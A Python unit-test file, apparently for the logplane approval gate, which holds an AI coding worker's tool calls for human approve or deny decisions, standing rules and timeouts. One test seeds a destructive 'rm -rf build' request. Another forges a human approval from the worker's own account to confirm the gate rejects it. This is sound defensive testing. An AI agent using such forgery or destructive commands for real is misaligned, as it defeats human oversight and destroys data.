        self.assertEqual("expired", approvals_view(
            bus.fetch_after(0, list(APPROVAL_TOPICS)))[0]["status"])
        self.set_rules(allow=["Read"])
        again = self.gate(sleep=lambda _: self.fail("wait restarted")).check("Read", call_id="late")
        self.assertEqual((DENY, "timeout"), (again.decision, again.source))

    def test_an_allow_returned_by_a_slow_poll_is_not_granted(self):
        elapsed = 0
        query = self.worker.query_all

        def slow_query(**options):
            nonlocal elapsed
            if "approval.resolved" in options["topics"]:
                request = bus.fetch_after(0, ["approval.requested"])[0]
                self.resolve(request)
                elapsed = 6
            return query(**options)

        self.worker.query_all = slow_query
        result = self.gate(clock=lambda: elapsed).check("Read")
        self.assertEqual((DENY, "timeout"), (result.decision, result.source))

    def test_slow_recheck_of_a_pending_call_is_still_a_live_poll(self):
        request = self.request(wait_seconds=5)
        now = request["ts"] + 4
        query = self.worker.query_all

        def answer_during_read(**options):
            nonlocal now
            if "approval.resolved" in options["topics"]:
                now = request["ts"] + 4.5
                self.resolve(request)
                now = request["ts"] + 6
            return query(**options)

        self.worker.query_all = answer_during_read
        with patch.object(bus.time, "time", side_effect=lambda: now):
            result = self.gate(wait_seconds=60).check("Bash", {"command": "git push"}, call_id="c1")
        self.assertEqual((DENY, "timeout"), (result.decision, result.source))

    def test_stopping_beats_a_human_answer_in_the_same_poll(self):
        stopped = False

        def answer(_):
            nonlocal stopped
            self.resolve(bus.fetch_after(0, ["approval.requested"])[0])
            stopped = True

        result = self.gate(sleep=answer, should_stop=lambda: stopped).check("Read")
        self.assertEqual((DENY, "error"), (result.decision, result.source))

    def test_stopping_beats_new_and_replayed_allow_rules(self):
        self.set_rules(allow=["Read"])
        self.assertTrue(self.gate().check("Read", call_id="first").allowed)
        stopped = self.gate(should_stop=lambda: True)
        for call_id in ("first", "second"):
            self.assertFalse(stopped.check("Read", call_id=call_id).allowed)
        self.assertEqual(1, len(bus.fetch_after(0, ["approval.rule_applied"])))

    def test_stop_or_deadline_during_rule_publication_prevents_allow(self):
        self.set_rules(allow=["Read"])
        publish = self.worker.publish
        returned = []

        def delayed(*args, **kwargs):
            returned.append(publish(*args, **kwargs))
            return returned[-1]

        self.worker.publish = delayed
        stopped = self.gate(should_stop=lambda: bool(returned)).check("Read")
        self.assertEqual((DENY, "error"), (stopped.decision, stopped.source))
        returned.clear()
        late = self.gate(clock=lambda: 6 if returned else 0).check("Read")
        self.assertEqual((DENY, "timeout"), (late.decision, late.source))

    def test_standalone_hook_sees_cancellation_without_a_local_stop_callback(self):
        self.set_rules(allow=["Read"])
        self.assertTrue(self.gate().check("Read", call_id="old").allowed)

        def answer_then_cancel(_):
            self.resolve(bus.fetch_after(0, ["approval.requested"])[0])
            self.human.publish("task.cancel_requested", {"task_id": 1, "reason": "stop"})

        result = self.gate(sleep=answer_then_cancel).check("Write")
        self.assertFalse(result.allowed)
        for call_id in ("old", "new"):
            self.assertFalse(self.gate().check("Read", call_id=call_id).allowed)

    def test_standing_rules_settle_calls_without_a_human_and_are_recorded(self):
        rules = self.set_rules(allow=["Bash:git status*"], deny=["Bash:git push*"])
        gate = self.gate()
        allowed = gate.check("Bash", {"command": "git status"}, call_id="a")
        denied = gate.check("Bash", {"command": "git push"}, call_id="b")
        self.assertEqual([(ALLOW, "rule"), (DENY, "rule")],
                         [(r.decision, r.source) for r in (allowed, denied)])
        applied = bus.fetch_after(0, ["approval.rule_applied"])
        self.assertEqual([rules["id"]] * 2, [event["caused_by"] for event in applied])
        self.assertEqual(["Bash:git status*", "Bash:git push*"],
                         [event["payload"]["rule"] for event in applied])
        self.assertEqual([], bus.fetch_after(0, ["approval.requested"]))

    def test_rules_set_under_the_workers_own_actor_are_ignored(self):
        self.set_rules(allow=["Bash"], actor="coder")
        ticks = iter(range(0, 100, 3))
        result = self.gate(clock=lambda: next(ticks)).check("Bash", {"command": "id"})
        self.assertEqual((DENY, "timeout"), (result.decision, result.source))

    def test_an_answer_recorded_by_the_worker_itself_is_never_accepted(self):
        # Even if a forged resolution reached history, the gate ignores it.
        forged = []
        elapsed = 0.0

        def forge(seconds):
            nonlocal elapsed
            elapsed += seconds
            if not forged:
                request = bus.fetch_after(0, ["approval.requested"])[0]
                with patch.object(bus, "_check_approval_references", lambda *a, **k: None):
                    forged.append(self.resolve(request, actor="coder"))

        result = self.gate(sleep=forge, clock=lambda: elapsed).check(
            "Bash", {"command": "id"})
        self.assertTrue(forged)
        self.assertEqual((DENY, "timeout"), (result.decision, result.source))
        row = approvals_view(bus.fetch_after(0, list(APPROVAL_TOPICS)))[0]
        self.assertEqual("pending", row["status"])

    def test_a_bus_failure_is_a_denial_not_an_exception(self):
        import httpx

        class Down(DirectBus):
            def query_all(self, **_):
                raise httpx.ConnectError("down")

        gate = self.gate()
        gate.bus = Down("coder")
        result = gate.check("Bash", {"command": "id"})
        self.assertEqual((DENY, "error"), (result.decision, result.source))
        self.assertEqual(DENY, self.gate().check("", {}).decision)

    def test_a_stopped_attempt_stops_waiting(self):
        result = self.gate(should_stop=lambda: True).check("Bash", {"command": "id"})
        self.assertEqual((DENY, "error"), (result.decision, result.source))

    def test_long_inputs_are_truncated_for_display_but_digested_whole(self):
        command = "echo " + "x" * 2000 + " done"
        self.set_rules(allow=["Bash:echo * done"])
        first = self.gate().check("Bash", {"command": command}, call_id="long")
        self.assertTrue(first.allowed)
        self.set_rules(deny=["Bash"])
        self.assertEqual(first, self.gate().check("Bash", {"command": command}, call_id="long"))
        payload = bus.fetch_after(0, ["approval.rule_applied"])[0]["payload"]
        self.assertEqual(500, len(payload["summary"]))
        self.assertEqual(input_digest({"command": command}), payload["input_digest"])

    def test_view_reports_expired_requests_once_the_attempt_has_ended(self):
        self.request()
        events = bus.fetch_after(0, list(APPROVAL_TOPICS))
        self.assertEqual("pending", approvals_view(
            events, active_assignments={ASSIGNMENT_ID: 1}, now=events[0]["ts"] + 3)[0]["status"])
        self.assertEqual("expired", approvals_view(events, active_assignments={})[0]["status"])

    def test_for_assignment_copies_the_attempt_identity(self):
        assignment = AssignmentContext(
            correlation_id=self.workflow, task_id=1, assignment_id=ASSIGNMENT_ID,
            assignment_event_id=self.assigned["id"], attempt=1, goal="g", assignee="coder",
            worker_instance_id="coder-1")
        gate = ApprovalGate.for_assignment(self.worker, assignment, wait_seconds=1)
        self.assertEqual((1, ASSIGNMENT_ID, self.assigned["id"], "coder-1", self.workflow),
                         (gate.task_id, gate.assignment_id, gate.assignment_event_id,
                          gate.worker_instance_id, gate.correlation_id))
        environment = gate_module.gate_environment(
            assignment, bus_url="http://127.0.0.1:8765", actor="coder", wait_seconds=30)
        rebuilt = gate_module.gate_from_environment(
            environment, bus_factory=lambda url, actor: DirectBus(actor))
        self.assertEqual((gate.task_id, gate.assignment_id, gate.assignment_event_id,
                          gate.worker_instance_id, gate.correlation_id, 30.0, "coder"),
                         (rebuilt.task_id, rebuilt.assignment_id, rebuilt.assignment_event_id,
                          rebuilt.worker_instance_id, rebuilt.correlation_id,
                          rebuilt.wait_seconds, rebuilt.bus.actor))


class ClaudeHookTests(ApprovalStorageCase):
    def hook(self, stdin, gate=None, environment=None):
        out = io.StringIO()
        code = gate_module.run_claude_hook(io.StringIO(stdin), out, environment or {}, gate=gate)
        self.assertEqual(0, code)
        return json.loads(out.getvalue())["hookSpecificOutput"]

    def test_hook_is_fenced_when_a_second_attempt_owns_the_same_task(self):
        self.set_rules(allow=["Read"])
        call = json.dumps({"tool_name": "Read", "tool_use_id": "same"})
        self.assertEqual("allow", self.hook(call, self.gate())["permissionDecision"])
        expiry = self.expire_assignment()
        second = bus.append_event("task.assigned", "pm", {
            **self.assigned["payload"], "assignment_id": "task:1:attempt:2", "attempt": 2,
        }, caused_by=expiry["id"], idempotency_key="assign:task:1:attempt:2")
        self.assertEqual("deny", self.hook(call, self.gate())["permissionDecision"])
        current = ApprovalGate.for_assignment(self.worker, AssignmentContext.from_event(second))
        self.assertEqual("allow", self.hook(call, current)["permissionDecision"])

    def test_the_hook_prints_the_gates_decision(self):
        self.set_rules(allow=["Bash:git status"], deny=["Write"])
        call = {"hook_event_name": "PreToolUse", "tool_name": "Bash",
                "tool_input": {"command": "git status"}, "tool_use_id": "toolu_1"}
        allowed = self.hook(json.dumps(call), gate=self.gate())
        self.assertEqual(("PreToolUse", "allow"),
                         (allowed["hookEventName"], allowed["permissionDecision"]))
        denied = self.hook(json.dumps({**call, "tool_name": "Write", "tool_use_id": "toolu_2",
                                       "tool_input": {"file_path": "a"}}), gate=self.gate())
        self.assertEqual("deny", denied["permissionDecision"])
        self.assertIn("standing deny rule", denied["permissionDecisionReason"])
        self.assertEqual(f"{ASSIGNMENT_ID}:toolu_1",
                         bus.fetch_after(0, ["approval.rule_applied"])[0]["payload"]["approval_id"])

    def test_anything_the_hook_cannot_establish_is_a_denial(self):
        for stdin, environment in (
            ("not json", {}),
            ("[]", {}),
            (json.dumps({"tool_input": {}}), {}),
            (json.dumps({"tool_name": "Bash"}), {}),  # no LOGPLANE_GATE_* variables
            (json.dumps({"tool_name": "Bash"}), {"LOGPLANE_GATE_URL": "http://127.0.0.1:1",
                                                 "LOGPLANE_GATE_ACTOR": "coder",
                                                 "LOGPLANE_GATE_TASK_ID": "one",
                                                 "LOGPLANE_GATE_ASSIGNMENT_ID": "a",
                                                 "LOGPLANE_GATE_ASSIGNMENT_EVENT_ID": "3",
                                                 "LOGPLANE_GATE_WORKER_INSTANCE_ID": "w"}),
        ):
            with self.subTest(stdin=stdin, environment=sorted(environment)):
                self.assertEqual("deny", self.hook(stdin, environment=environment)["permissionDecision"])

    def test_the_hook_marks_itself_as_waiting_only_while_it_waits(self):
        waiting = Path(self.temp_dir.name) / "waiting"
        waiting.mkdir()
        seen = []

        class Watching:
            wait_seconds = 30

            def check(self, *args, **kwargs):
                seen.append(gate_module.approval_pending(waiting))
                return self_gate.check(*args, **kwargs)

        self.set_rules(allow=["Read"])
        self_gate = self.gate()
        self.hook(json.dumps({"tool_name": "Read", "tool_input": {"file_path": "a"}}),
                  gate=Watching(), environment={"LOGPLANE_GATE_WAITING_DIR": str(waiting)})
        self.assertEqual([True], seen)
        self.assertFalse(gate_module.approval_pending(waiting))
        (waiting / "stale.wait").write_text("1.0")
        (waiting / "junk.wait").write_text("not a number")
        self.assertFalse(gate_module.approval_pending(waiting))
        self.assertFalse(gate_module.approval_pending(waiting / "missing"))

    def test_the_cli_exposes_the_hook(self):
        out = io.StringIO()
        with patch("sys.stdin", io.StringIO("not json")), patch.dict("os.environ", {}, clear=False):
            self.assertEqual(0, logplane_cli.main(["gate", "claude-hook"], stdout=out))
        self.assertEqual("deny", json.loads(out.getvalue())["hookSpecificOutput"]["permissionDecision"])


class StoredLog:
    """ObserverClient's read methods over the real storage layer."""

    iter_events = ObserverClient.iter_events

    def health(self):
        events = bus.fetch_after(0, None, 10_000)
        return {"ok": True, "last_event_id": events[-1]["id"] if events else 0}

    def query(self, *, after_id=0, topics=None, limit=1000, correlation_id=None):
        return bus.fetch_after(after_id, topics, limit, correlation_id)

    query_all = query

    def close(self):
        pass


class ApprovalCliTests(ApprovalStorageCase):
    def run_cli(self, *argv):
        out, err = io.StringIO(), io.StringIO()

        def publish(_args, intent):
            try:
                return bus.append_event(
                    intent["topic"], intent["actor"], intent["payload"], intent.get("caused_by"),
                    intent.get("idempotency_key"), intent["schema_version"],
                    intent.get("correlation_id"))
            except bus.EventValidationError as exc:
                import httpx
                request = httpx.Request("POST", "http://bus/events")
                raise httpx.HTTPStatusError("refused", request=request, response=httpx.Response(
                    422, json={"detail": str(exc)}, request=request)) from exc

        with patch.object(approval_cli, "_publish", publish):
            code = logplane_cli.main(["--url", "http://bus", *argv], stdout=out, stderr=err,
                                     client_factory=lambda url, token=None: StoredLog(),
                                     clock=lambda: self.assigned["ts"] + 10)
        return code, out.getvalue(), err.getvalue()

    def test_list_approve_and_deny(self):
        first, second = self.request(), self.request(approval_id="b", summary="rm -rf build")
        code, out, _ = self.run_cli("approvals")
        self.assertEqual(0, code)
        self.assertIn(f"#{first['id']} pending · task 1 · coder wants Bash", out)
        self.assertIn(f"logplane approve {first['id']}", out)
        self.assertIn("rm -rf build", out)

        code, out, _ = self.run_cli("approve", str(first["id"]))
        self.assertEqual(0, code, out)
        self.assertIn("Approved Bash for task 1", out)
        code, out, _ = self.run_cli("deny", str(second["id"]), "--reason", "too risky", "--json")
        self.assertEqual(("deny", "too risky"),
                         (lambda p: (p["decision"], p["reason"]))(json.loads(out)["payload"]))

        code, out, _ = self.run_cli("approvals", "--json")
        self.assertEqual([], json.loads(out)["approvals"])
        code, out, _ = self.run_cli("approvals", "--all", "--json")
        self.assertEqual(["allowed", "denied"], [row["status"] for row in json.loads(out)["approvals"]])
        self.assertEqual(["human", "human"], [row["resolved_by"] for row in json.loads(out)["approvals"]])

    def test_an_empty_workflow_filter_is_an_error_not_a_silent_no_op(self):
        self.request()
        code, out, err = self.run_cli("approvals", "--workflow", "")
        self.assertEqual((2, ""), (code, out))
        self.assertIn("--workflow is empty", err)
        rows = json.loads(self.run_cli("approvals", "--workflow", self.workflow, "--json")[1])
        self.assertEqual(1, len(rows["approvals"]))

    def test_refusals_are_explained(self):
        request = self.request()
        self.assertEqual(0, self.run_cli("approve", str(request["id"]))[0])
        code, _, err = self.run_cli("deny", str(request["id"]), "--reason", "late",
                                    "--idempotency-key", "second")
        self.assertEqual(4, code)
        self.assertIn("already resolved", err)
        code, _, err = self.run_cli("approve", str(self.assigned["id"]))
        self.assertEqual(2, code)
        self.assertIn("is not an approval request", err)

    def test_an_expired_request_cannot_be_answered(self):
        request = self.request()
        bus.append_event("task.cancel_requested", "human", {"task_id": 1, "reason": "stop"})
        bus.append_event("task.cancelled", "pm", {
            "task_id": 1, "cancel_request_event_id": 5, "reason": "stop",
            "last_assignment_id": ASSIGNMENT_ID, "attempts": 1}, caused_by=5)
        code, out, err = self.run_cli("approve", str(request["id"]))
        self.assertEqual((4, ""), (code, out))
        self.assertIn("has expired", err)
        self.assertEqual([], bus.fetch_after(0, ["approval.resolved"]))

    def test_completion_between_cli_precheck_and_answer_is_refused_by_bus(self):
        from logplane import operator_controls
        request = self.request()
        original = operator_controls.read_snapshot

        def read_then_finish(client):
            snapshot = original(client)
            self.worker.publish("task.completed", {
                "task_id": 1, "assignment_id": ASSIGNMENT_ID,
                "worker_instance_id": "coder-1", "summary": "finished",
            }, caused_by=self.assigned["id"])
            return snapshot

        with patch.object(operator_controls, "read_snapshot", read_then_finish):
            code, _, err = self.run_cli("approve", str(request["id"]))
        self.assertEqual(4, code)
        self.assertIn("no longer active", err)
        self.assertEqual([], bus.fetch_after(0, ["approval.resolved"]))

    def test_timeout_and_stop_close_requests_during_a_live_attempt(self):
        self.request(approval_id="timed-out", wait_seconds=1)
        stopped = False

        def stop(_):
            nonlocal stopped
            stopped = True

        self.assertFalse(self.gate(wait_seconds=60, sleep=stop, should_stop=lambda: stopped)
                         .check("Read", call_id="stopped").allowed)
        self.assertEqual([], json.loads(self.run_cli("approvals", "--json")[1])["approvals"])
        rows = json.loads(self.run_cli("approvals", "--all", "--json")[1])["approvals"]
        self.assertEqual(["expired", "expired"], [row["status"] for row in rows])
        for row in rows:
            for cmd in ("approve", "deny"):
                code, _, err = self.run_cli(cmd, str(row["request_event_id"]), "--reason", "late")
                self.assertEqual(4, code)
                self.assertIn("has expired", err)
        self.assertEqual([], bus.fetch_after(0, ["approval.resolved"]))

    def test_retrying_the_same_answer_is_idempotent(self):
        request = self.request()
        first = json.loads(self.run_cli("approve", str(request["id"]), "--json")[1])
        again = json.loads(self.run_cli("approve", str(request["id"]), "--json")[1])
        self.assertEqual(first["id"], again["id"])

    def test_timely_answer_remains_idempotent_after_its_deadline(self):
        request = self.request(wait_seconds=5)
        with patch.object(bus.time, "time", return_value=request["ts"] + 1):
            event = self.human.publish("approval.resolved", {
                "task_id": 1, "assignment_id": ASSIGNMENT_ID,
                "approval_id": request["payload"]["approval_id"], "decision": ALLOW,
            }, caused_by=request["id"], idempotency_key=f"operator:approval:{request['id']}")
        code, out, err = self.run_cli("approve", str(request["id"]), "--json")
        self.assertEqual(0, code, err)
        self.assertEqual(event["id"], json.loads(out)["id"])
        rows = json.loads(self.run_cli("approvals", "--all", "--json")[1])["approvals"]
        self.assertEqual("allowed", rows[0]["status"])

    def test_retrying_the_same_answer_after_attempt_completion_remains_idempotent(self):
        request = self.request()
        first = json.loads(self.run_cli("approve", str(request["id"]), "--json")[1])
        self.worker.publish(
            "task.completed",
            {"task_id": 1, "assignment_id": ASSIGNMENT_ID, "worker_instance_id": "coder-1",
             "summary": "done"},
            caused_by=self.assigned["id"],
        )
        code, out, err = self.run_cli("approve", str(request["id"]), "--json")
        self.assertEqual((0, ""), (code, err))
        self.assertEqual(first["id"], json.loads(out)["id"])
        # A conflicting answer after completion still surfaces the bus refusal, not "expired".
        code, _, err = self.run_cli("deny", str(request["id"]), "--reason", "too late",
                                    "--idempotency-key", "other-key")
        self.assertEqual(4, code)
        self.assertIn("already resolved", err)

    def test_ended_attempts_are_not_listed_as_waiting(self):
        self.request()
        bus.append_event("task.cancel_requested", "human", {"task_id": 1, "reason": "stop"})
        bus.append_event("task.cancelled", "pm", {
            "task_id": 1, "cancel_request_event_id": 5, "reason": "stop",
            "last_assignment_id": ASSIGNMENT_ID, "attempts": 1}, caused_by=5)
        self.assertEqual([], json.loads(self.run_cli("approvals", "--json")[1])["approvals"])
        rows = json.loads(self.run_cli("approvals", "--all", "--json")[1])["approvals"]
        self.assertEqual(["expired"], [row["status"] for row in rows])

    def test_stopped_worker_is_ineligible_before_the_pm_expires_its_assignment(self):
        request = self.request()
        self.worker.publish("agent.stopped", {"name": "coder", "instance_id": "coder-1",
                                              "requested": True})
        self.assertEqual([], json.loads(self.run_cli("approvals", "--json")[1])["approvals"])
        self.assertEqual(4, self.run_cli("approve", str(request["id"]))[0])
        self.set_rules(allow=["Read"])
        self.assertFalse(self.gate().check("Read").allowed)

    def test_workflow_pause_fences_requests_before_the_pm_acknowledges_it(self):
        self.set_rules(allow=["Read"])
        self.assertTrue(self.gate().check("Read", call_id="seen").allowed)
        request = self.request()
        self.human.publish("workflow.pause_requested", {"reason": "hold"},
                           correlation_id=self.workflow)
        self.assertFalse(self.gate().check("Read", call_id="seen").allowed)
        self.assertEqual([], json.loads(self.run_cli("approvals", "--json")[1])["approvals"])
        code, _, err = self.run_cli("approve", str(request["id"]))
        self.assertEqual(4, code)
        self.assertIn("has expired", err)

    def test_rules_show_set_and_clear(self):
        code, out, _ = self.run_cli("approval-rules", self.workflow)
        self.assertIn("no standing rules", out)
        code, out, err = self.run_cli("approval-rules", self.workflow, "--allow", "Read",
                                      "--allow", "Bash:git status*", "--deny", "Bash:git push*",
                                      "--reason", "overnight")
        self.assertEqual(0, code, err)
        self.assertIn("1 deny, 2 allow", out)
        shown = json.loads(self.run_cli("approval-rules", self.workflow, "--json")[1])
        self.assertEqual([{"tool": "Bash", "input": "git push*"}], shown["deny"])
        self.assertEqual([{"tool": "Read"}, {"tool": "Bash", "input": "git status*"}], shown["allow"])
        self.assertEqual("human", shown["set_by"])

        for argv in (("--allow", "Read"), ("--clear", "--allow", "Read", "--reason", "x"),
                     ("--allow", "Bash:", "--reason", "x")):
            with self.subTest(argv=argv):
                self.assertEqual(2, self.run_cli("approval-rules", self.workflow, *argv)[0])
        self.assertEqual(0, self.run_cli("approval-rules", self.workflow, "--clear",
                                         "--reason", "done")[0])
        self.assertIn("no standing rules", self.run_cli("approval-rules", self.workflow)[1])


if __name__ == "__main__":
    unittest.main()
